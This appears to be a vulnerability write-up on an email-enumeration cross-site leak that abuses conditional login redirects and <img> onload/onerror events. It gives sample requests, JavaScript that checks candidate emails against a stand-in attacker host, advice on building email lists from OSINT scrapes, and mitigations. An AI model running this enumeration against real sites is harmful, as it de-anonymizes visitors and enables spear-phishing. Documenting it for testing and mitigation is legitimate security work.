# Conditional Login Redirect Email Oracle via Image Tag Events

**Severity**: P3 — Email/identity enumeration at scale

## Overview

Auth flows with `continue`/`redirect_uri` parameter + email parameter that gates redirect to matching session → cross-site oracle. Redirect to image URL → `onload` if email matches authenticated session; `onerror` if not. `<img>` elements fire without DOM attachment → ~1,000 checks per 25 seconds. Two-minute victim page visit = ~5,000 candidate emails enumerated.

Pattern applies to any service where: login/SSO accepts `continue`/`next`/`redirect_uri`; user-identity param conditionally gates redirect; redirect destination can point to observable image URL.

## Indicators of Vulnerability

- Login/auth endpoint accepts `continue`, `next`, or `redirect_uri`.
- Email/username alongside `continue` → different redirect behavior if matches session.
- Redirect destination not strict-allowlisted → can point to arbitrary image.
- `onload`/`onerror` differ based on session state.
- No `Cross-Origin-Opener-Policy` blocking cross-origin navigation observation.

## Exploitation Methodology

### Step 1: ID conditional redirect endpoint

```
GET /signin?continue=https://target.example.com/image.png&email=victim@example.com HTTP/1.1
Host: accounts.target.example.com
```

- Authenticated as `victim@example.com` → 302 to `continue` → image loads → `onload`.
- Authenticated as different account → login page returned → `onerror`.
- Not authenticated → login page → `onerror`.

### Step 2: Confirm oracle via `<img>` events

```javascript
function checkEmail(email) {
    var img = new Image();
    img.onload = function() {
        // Match — visitor authenticated as this email
        reportMatch(email);
    };
    img.onerror = function() {
        // No match
    };
    img.src = buildLoginRedirectURL(email);
}

function buildLoginRedirectURL(email) {
    var imageURL = encodeURIComponent('https://static.attacker.example.com/1x1.png');
    return 'https://accounts.target.example.com/signin'
         + '?continue=' + imageURL
         + '&email=' + encodeURIComponent(email);
}
```

### Step 3: High-throughput enumeration

```javascript
// No DOM attachment needed — browser connection pool provides natural throttling
candidateEmails.forEach(checkEmail);
// ~1,000 emails per 25 seconds. 2-minute visit = ~5,000 candidates.
```

### Step 4: Build candidate lists

- IP geolocation → narrow to country/city/corporate AS range
- Corporate network detection → enumerate `firstname.lastname@company.com`
- Targeted ad audiences → demographic filtering
- LinkedIn/OSINT scrapes → generate `firstname.lastname@domain.com` list

## Example Requests and Responses

### Match case

```
GET /signin?continue=https%3A%2F%2Fstatic.attacker.example.com%2F1x1.png&email=alice%40target.example.com HTTP/1.1
Host: accounts.target.example.com
Cookie: session=<alice_session>

HTTP/1.1 302 Found
Location: https://static.attacker.example.com/1x1.png
```

**Observable:** `img.onload` fires.

### No-match case

```
GET /signin?continue=https%3A%2F%2Fstatic.attacker.example.com%2F1x1.png&email=bob%40target.example.com HTTP/1.1
Host: accounts.target.example.com
Cookie: session=<alice_session>

HTTP/1.1 200 OK
Content-Type: text/html
[Login page HTML]
```

**Observable:** `img.onerror` fires.

### Unauthenticated case

```
GET /signin?continue=https%3A%2F%2Fstatic.attacker.example.com%2F1x1.png&email=alice%40target.example.com HTTP/1.1
Host: accounts.target.example.com

HTTP/1.1 200 OK
Content-Type: text/html
[Login page HTML]
```

**Observable:** `img.onerror` fires — oracle correctly signals no session.

## Validation and Impact Demonstration

1. Log into `accounts.target.example.com` as test account with known email.
2. From attacker page (no target cookies), load crafted `<img>` URL targeting known email.
3. `onload` fires for matching email.
4. Change email parameter to non-existent → `onerror` fires.
5. Fully unauthenticated session → `onerror` for all → confirms oracle is session-dependent.

**What this enables:**
- Silent high-throughput enumeration of visitor's authenticated email across any provider using conditional login redirects
- Identity de-anonymization: correlate real email with browsing activity on attacker page
- Spear-phishing: dynamically serve personalized phishing page once identity confirmed
- Account existence at scale: determine registered emails without server-side rate limits (all requests from victim's browser)
- Corporate OSINT chain: if visitor on corporate network, email determined in seconds via employee list

## Key Takeaways

- Conditional redirect based on authenticated identity = reliable cross-site oracle when destination observable cross-origin.
- `<img>` `onload`/`onerror` = most portable XS-Leak primitive — cross-origin, no special permissions, no DOM attachment needed.
- ~1,000 checks per 25 seconds is practical for targeted enumeration within normal page visit.
- Pattern extends beyond email: any identity-conditional redirect (username, phone, account tier, org membership) creates same oracle.
- Mitigations must address redirect behavior (strict `continue` allowlists, CSRF on redirect params, remove identity-conditional redirect params) — not rate limiting, since all requests originate from victim's browser.
